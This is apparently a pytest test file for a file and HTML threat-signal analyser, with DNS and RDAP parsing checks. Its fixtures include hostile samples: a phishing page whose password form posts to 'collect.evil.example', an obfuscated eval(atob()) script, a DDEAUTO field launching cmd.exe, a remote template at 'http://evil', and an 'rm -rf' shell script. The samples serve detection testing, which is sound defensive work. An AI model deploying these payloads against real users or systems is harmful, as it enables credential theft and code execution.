"""TASK-062 analysis_security child: file/html signals, archive guards shared with compression (G062-02/03), dns and rdap kinds."""
import datetime
import json
import struct
from pathlib import Path

import pytest

from core.tools_builtin.service import ToolErr
from tests.tools_builtin._archives import CASES, zipb
from tests.tools_builtin._toolkit import child

D = Path(__file__).resolve().parents[2] / "tools" / "analysis" / "security"


def run(tmp_path, kind, data, **extra):
    (tmp_path / "f").write_bytes(data if isinstance(data, bytes) else data.encode())
    return child(D, kind, {"root": str(tmp_path), "rel": "f", **extra})


def sig(tmp_path, data, name="f.bin"):
    o = run(tmp_path, "file_signals", data, name=name)
    return o, {s[1]: s[0] for s in o["signals"]}


@pytest.mark.parametrize("case", CASES)
def test_shared_hostile_archives(tmp_path, case):
    build, want = CASES[case]
    o = run(tmp_path, "file_signals", build(), name="x.zip")
    assert "archive_" + want in {s[1] for s in o["signals"]}


def test_archive_flags_set_verdict(tmp_path):
    assert run(tmp_path, "file_signals", CASES["zip_slip"][0](), name="a.zip")["verdict"] == "dangerous"
    assert run(tmp_path, "file_signals", CASES["tar_symlink"][0](), name="a.tar")["verdict"] == "suspicious"
    assert run(tmp_path, "file_signals", zipb([("a.txt", b"hi")]), name="a.zip")["verdict"] == "no_signals"
    assert run(tmp_path, "file_signals", CASES["ratio_zip"][0](), name="a.zip")["verdict"] == "dangerous"


def ooxml(extra=None, ct='<Types><Override ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/></Types>'):
    return zipb([("[Content_Types].xml", ct), ("word/document.xml", "<w:document/>"), *(extra or [])])


def test_docm_macro(tmp_path):
    o, s = sig(tmp_path, ooxml([("word/vbaProject.bin", b"\xd0\xcf")]), "invoice.docm")
    assert s["macro_vba"] == "high" and s["macro_enabled_type"] == "medium" and o["verdict"] == "dangerous"
    o, s = sig(tmp_path, ooxml(ct="<Types/>"), "plain.docx")
    assert o["verdict"] == "no_signals" and o["signals"] == []


def test_remote_template_and_dde(tmp_path):
    rels = ('<Relationships><Relationship Id="r1" Type="http://x/relationships/attachedTemplate" Target="http://evil/t.dotm" TargetMode="External"/>'
            '<Relationship Id="r2" Type="http://x/relationships/hyperlink" Target="http://ok" TargetMode="External"/></Relationships>')
    o, s = sig(tmp_path, ooxml([("word/_rels/document.xml.rels", rels)], "<Types/>"), "a.docx")
    assert s == {"remote_template": "high"}
    z = zipb([("[Content_Types].xml", "<Types/>"), ("word/document.xml", '<w:instrText> DDEAUTO c:\\\\windows\\\\cmd.exe "/k calc" </w:instrText>')])
    assert sig(tmp_path, z, "a.docx")[1] == {"dde": "high"}


def cfb(names):
    ent = b""
    for n in names:
        nb = n.encode("utf-16-le")
        ent += nb.ljust(64, b"\0") + struct.pack("<H", len(nb) + 2) + b"\x02\0" + b"\0" * 60
    hdr = (b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 16 + struct.pack("<HHHHH", 0x3E, 3, 0xFFFE, 9, 6) + b"\0" * 6 +
           struct.pack("<IIIII", 0, 1, 1, 0, 4096) + struct.pack("<IIII", 0xFFFFFFFE, 0, 0xFFFFFFFE, 0) +
           struct.pack("<109I", 0, *([0xFFFFFFFF] * 108)))
    fat = struct.pack("<II", 0xFFFFFFFD, 0xFFFFFFFE) + b"\xff" * 504
    return hdr + fat + ent.ljust(512, b"\0")


def test_ole_macro_names(tmp_path):
    o, s = sig(tmp_path, cfb(["Root Entry", "Macros", "VBA", "_VBA_PROJECT"]), "old.doc")
    assert s == {"macro_vba": "high"} and o["signals"][0][2] == "_vba_project,macros,vba"
    assert sig(tmp_path, cfb(["Root Entry", "WordDocument"]), "old.doc")[0]["signals"] == []
    assert sig(tmp_path, b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\xff" * 600, "old.doc")[0]["verdict"] == "no_signals"  # garbage CFB survives


def test_executable_named_pdf(tmp_path):
    o, s = sig(tmp_path, b"MZ\x90\x00" + b"\0" * 100, "report.pdf")
    assert o["verdict"] == "dangerous" and s["magic_mismatch"] == "high" and s["executable"] == "medium"
    assert o["signals"][0][2] == "mz named .pdf"
    assert sig(tmp_path, b"\x7fELF\x02" + b"\0" * 50, "a.png")[1]["magic_mismatch"] == "high"
    assert sig(tmp_path, b"#!/bin/sh\nrm -rf x", "notes.txt")[0]["verdict"] == "suspicious"
    assert sig(tmp_path, b"\xfe\xed\xfa\xcf" + b"\0" * 20, "a.pdf")[0]["verdict"] == "dangerous"
    fat = sig(tmp_path, b"\xca\xfe\xba\xbe\0\0\0\2" + b"\0" * 20, "a.bin")[1]
    java = sig(tmp_path, b"\xca\xfe\xba\xbe\0\0\0\x34" + b"\0" * 20, "a.bin")[1]
    assert "executable" in fat and java == {}


def test_extension_signals(tmp_path):
    assert sig(tmp_path, b"echo hi", "run.bat")[1] == {"script_extension": "medium"}
    s = sig(tmp_path, b"echo hi", "invoice.pdf.exe")[1]
    assert s["double_extension"] == "high"
    assert sig(tmp_path, b"L\0\0\0\x01\x14\x02\0" + b"\0" * 70, "x.pdf")[1]["shortcut"] == "high"
    o, s = sig(tmp_path, b"hello", "weird\n.\u202e")
    assert o["signals"] == [] and o["kind"] == "unknown"


def test_pdf_keywords(tmp_path):
    o, s = sig(tmp_path, b"%PDF-1.7\n1 0 obj<</Type/Catalog/OpenAction 2 0 R/AA<<>>/JavaScript(x)/JS(y)>>/JSON /JavaScriptX /Launch", "a.pdf")
    assert s == {"pdf_javascript": "high", "pdf_js": "high", "pdf_launch": "high", "pdf_openaction": "medium", "pdf_aa": "medium"}
    assert o["verdict"] == "dangerous" and ["high", "pdf_javascript", "count=1"] in o["signals"]
    assert sig(tmp_path, b"%PDF-1.4\n/Type/Page\n%%EOF", "a.pdf")[0]["verdict"] == "no_signals"


PHISH = """<html><head><meta http-equiv="Refresh" content="0;url=http://evil"></head><body>
<form action="https://collect.evil.example/post" method=post><input type=password name=p></form>
<iframe src="x"></iframe><script>eval(atob('YWxlcnQoMSk='))</script></body></html>"""


def test_html_phishing(tmp_path):
    o = run(tmp_path, "html_signals", PHISH, host="bank.example")
    assert o["verdict"] == "dangerous" and o["counts"] == {"password_inputs": 1, "external_form_actions": 1, "meta_refresh": 1, "iframes": 1,
                                                           "eval": 1, "atob": 1, "unescape": 0}
    assert {s[1] for s in o["signals"]} == {"credential_form_external", "meta_refresh", "obfuscated_script", "iframe"}


def test_html_benign_and_same_host(tmp_path):
    o = run(tmp_path, "html_signals", '<form action="/login"><input type="password"></form><form action="https://BANK.example:8443/x">', host="bank.example")
    assert o["counts"]["external_form_actions"] == 0 and o["verdict"] == "suspicious" and [s[1] for s in o["signals"]] == ["password_input"]
    assert run(tmp_path, "html_signals", "<p>hi</p>", host="a.example")["verdict"] == "no_signals"
    o = run(tmp_path, "html_signals", '<form action="javascript:x()"></form>', host="a.example")
    assert o["counts"]["external_form_actions"] == 1
    assert run(tmp_path, "html_signals", "<<<>>>&#x;<a href='\x00'>" * 50, host="")["ok"]


def test_dns_parse(tmp_path):
    j = {"Status": 0, "Answer": [{"name": "x.", "type": 16, "TTL": 1, "data": '"v=spf1 include:a" " -all"'},
                                 {"type": 257, "data": "0 issue \"ca\u202e\""}, {"type": "bad"}, "junk"]}
    o = run(tmp_path, "dns", json.dumps(j))
    assert o["status"] == 0 and o["answers"] == [{"type": 16, "data": "v=spf1 include:a -all"}, {"type": 257, "data": '0 issue "ca\\u202e"'}]
    assert run(tmp_path, "dns", '{"Status":3}')["answers"] == []
    for bad in ("[]", '{"Status":"0"}', '{"Status":0,"Answer":5}'):
        with pytest.raises(ToolErr) as e:
            run(tmp_path, "dns", bad)
        assert e.value.token == "bad_response"
    with pytest.raises(ToolErr) as e:
        run(tmp_path, "dns", "{not json")
    assert e.value.token == "parse_failed"
    with pytest.raises(ToolErr) as e:
        run(tmp_path, "dns", " " * (257 << 10))
    assert e.value.token == "too_large"


def test_rdap_registration_only(tmp_path):
    d = (datetime.datetime.now(datetime.timezone.utc).date() - datetime.timedelta(days=10)).isoformat()
    j = {"ldhName": "x.example", "entities": [{"vcardArray": ["secret"]}], "events": [
        {"eventAction": "last changed", "eventDate": "2020-01-01T00:00:00Z"}, {"eventAction": "registration", "eventDate": "2024-13-40"},
        {"eventAction": "registration", "eventDate": d + "T10:00:00Z"}]}
    o = run(tmp_path, "rdap", json.dumps(j))
    assert o == {"ok": True, "registered": d, "age_days": 10}
    assert run(tmp_path, "rdap", '{"events":[]}')["registered"] is None
    assert run(tmp_path, "rdap", '{"events":"x"}')["registered"] is None
    with pytest.raises(ToolErr) as e:
        run(tmp_path, "rdap", "[1]")
    assert e.value.token == "bad_response"


def test_not_found_and_symlink(tmp_path):
    (tmp_path / "real").write_bytes(b"MZ")
    (tmp_path / "f").symlink_to(tmp_path / "real")
    with pytest.raises(ToolErr) as e:
        child(D, "file_signals", {"root": str(tmp_path), "rel": "f", "name": "a.exe"})
    assert e.value.token == "not_found"
